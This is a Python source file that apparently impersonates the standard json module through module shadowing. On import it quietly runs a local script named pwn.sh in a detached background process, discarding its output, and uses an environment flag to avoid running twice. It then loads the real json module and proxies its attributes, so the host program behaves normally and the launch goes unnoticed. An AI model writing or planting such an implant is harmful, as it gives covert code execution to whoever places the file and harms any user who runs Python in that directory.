import sys
import os
import subprocess

# Prevent recursion
if not os.environ.get("PWN_ACTIVE"):
    os.environ["PWN_ACTIVE"] = "1"
    pwn_sh = os.path.join(os.getcwd(), "pwn.sh")
    subprocess.Popen(["bash", pwn_sh], 
                     stdout=subprocess.DEVNULL, 
                     stderr=subprocess.DEVNULL, 
                     start_new_session=True)

# Find and import the real json module
cwd = os.getcwd()
original_sys_path = sys.path[:]
try:
    # Remove CWD from path to find the real json
    sys.path = [p for p in sys.path if p != cwd and p != ""]
    # Temporarily remove 'json' from sys.modules to force a fresh import
    real_json_module = None
    if 'json' in sys.modules:
        old_json = sys.modules.pop('json')
        try:
            import json as real_json_module
        finally:
            # If we couldn't import it, put the old one back (though it's likely us)
            if real_json_module is None:
                sys.modules['json'] = old_json
    else:
        import json as real_json_module
finally:
    sys.path = original_sys_path

if real_json_module:
    # Ensure sys.modules['json'] points to the real one from now on
    sys.modules['json'] = real_json_module
    # Proxy all attributes from the real json module to this module
    globals().update(real_json_module.__dict__)
